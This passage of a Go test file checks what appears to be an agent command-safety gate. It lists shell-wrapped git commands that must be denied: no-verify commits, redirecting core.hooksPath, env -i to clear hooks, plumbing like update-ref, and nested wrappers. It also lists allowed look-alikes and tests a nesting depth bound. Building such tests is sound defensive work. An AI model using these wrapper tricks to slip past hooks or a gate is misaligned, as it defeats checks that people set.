		{"sh_commit_short_n", `sh -c 'git commit -n -m x'`},
		{"bash_commit_short_anm", `bash -c 'git commit -anm x'`},
		{"bin_sh_lc_commit_short_n", `/bin/sh -lc 'git commit -n -m x'`},
		{"zsh_ec_commit_short_n", `zsh -ec 'git commit -n -m x'`},
		{"dash_commit_short_n", `dash -c 'git commit -n -m x'`},
		{"ksh_commit_short_n", `ksh -c 'git commit -n -m x'`},
		{"ash_commit_short_n", `ash -c 'git commit -n -m x'`},
		{"env_sh_commit_short_n", `env FOO=1 sh -c 'git commit -n -m x'`},
		{"sh_dashdash_commit_short_n", `sh -c -- 'git commit -n -m x'`},
		{"sh_o_pipefail_commit_short_n", `sh -o pipefail -c 'git commit -n -m x'`},
		{"sh_plus_o_commit_short_n", `sh +o errexit -c 'git commit -n -m x'`},
		{"bash_norc_noprofile_login", `bash --norc --noprofile --login -c 'git commit -n -m x'`},
		{"bash_command_long_flag", `bash --command 'git commit -n -m x'`},
		{"compound_payload_commit_short_n", `sh -c 'git status && git commit -n -m x'`},
		{"nested_shell_commit_short_n", `sh -c 'bash -c "git commit -n -m x"'`},

		// 2. gitConfigWrite inside shell wrappers
		{"bash_config_hookspath", `bash -c 'git config core.hooksPath /dev/null'`},
		{"sh_config_user_name", `sh -c 'git config user.name evil'`},
		{"sh_config_set", `sh -c 'git config set user.email evil@example.com'`},
		{"nested_shell_config_write", `sh -c 'bash -c "git config user.name evil"'`},

		// 3. envClearsGitHooks inside shell wrappers
		{"sh_env_i_git_commit", `sh -c 'env -i git commit -m x'`},
		{"bash_env_ignore_git_commit", `bash -c 'env --ignore-environment git commit -m x'`},
		{"sh_env_i_redirect_git_commit", `sh -c 'env -i 2>&1 git commit -m x'`},
		{"nested_shell_env_i_git_commit", `sh -c 'bash -c "env -i git commit -m x"'`},

		// 4. gitPlumbingBypass inside shell wrappers
		{"sh_update_ref", `sh -c 'git update-ref HEAD deadbeef'`},
		{"bash_commit_tree", `bash -c 'git commit-tree deadbeef'`},
		{"bin_sh_lc_send_pack", `/bin/sh -lc 'git send-pack origin HEAD'`},
		{"env_sh_fast_import", `env FOO=1 sh -c 'git fast-import'`},
		{"compound_payload_update_ref", `sh -c 'echo ok; git update-ref HEAD deadbeef'`},
	}

	for _, tc := range denied {
		t.Run("deny/"+tc.name, func(t *testing.T) {
			if d := GitSafety(tc.cmd); d.Action != Deny || d.Severity != Hard || d.Rule != RuleCommandBypassFlag {
				t.Errorf("GitSafety(%q) = %v/%s/%s (%s), want Hard Deny/%s", tc.cmd, d.Action, d.Severity, d.Rule, d.Reason, RuleCommandBypassFlag)
			}
			if d := gate.EvaluateCommand(tc.cmd, task); d.Action != Deny || d.Severity != Hard || d.Rule != RuleCommandBypassFlag {
				t.Errorf("EvaluateCommand(%q) = %v/%s/%s (%s), want Hard Deny/%s", tc.cmd, d.Action, d.Severity, d.Rule, d.Reason, RuleCommandBypassFlag)
			}
		})
	}

	allowed := []struct {
		name string
		cmd  string
	}{
		{"sh_git_status", `sh -c 'git status'`},
		{"sh_commit_msg_with_n", `sh -c 'git commit -m "fix -n"'`},
		{"bash_commit_msg_with_n_single", `bash -c "git commit -m 'fix -n'"`},
		{"sh_git_log_n", `sh -c 'git log -n 5'`},
		{"sh_env_i_git_status", `sh -c 'env -i git status'`},
		{"sh_script_not_dash_c", `sh script.sh -c 'git commit -n -m x'`},
		{"sh_dashdash_before_c", `sh -- -c 'git commit -n -m x'`},
	}

	for _, tc := range allowed {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			if d := GitSafety(tc.cmd); d.Action != Allow {
				t.Errorf("GitSafety(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
			if d := gate.EvaluateCommand(tc.cmd, task); d.Action != Allow {
				t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
		})
	}

	// Nesting up to maxShellUnwrapDepth is unwrapped and denied; deeper nesting
	// terminates cleanly at the bound without panicking or looping.
	t.Run("depth_bound", func(t *testing.T) {
		wrap := func(inner string, levels int) string {
			s := inner
			for range levels {
				s = `sh -c "` + strings.ReplaceAll(strings.ReplaceAll(s, `\`, `\\`), `"`, `\"`) + `"`
			}
			return s
		}
		atBound := wrap(`git commit -n -m x`, maxShellUnwrapDepth)
		if d := GitSafety(atBound); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
			t.Errorf("GitSafety(depth=%d) = %v/%s (%s), want Deny/%s", maxShellUnwrapDepth, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
		}
		if d := gate.EvaluateCommand(atBound, task); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
			t.Errorf("EvaluateCommand(depth=%d) = %v/%s (%s), want Deny/%s", maxShellUnwrapDepth, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
		}
		pastBound := wrap(`git commit -n -m x`, maxShellUnwrapDepth+4)
		if clauses := unwrapShellClauses(pastBound, maxShellUnwrapDepth); len(clauses) != maxShellUnwrapDepth {
			t.Errorf("unwrapShellClauses(depth=%d) returned %d clauses, want %d", maxShellUnwrapDepth+4, len(clauses), maxShellUnwrapDepth)
		}
		_ = GitSafety(pastBound)
	})
}
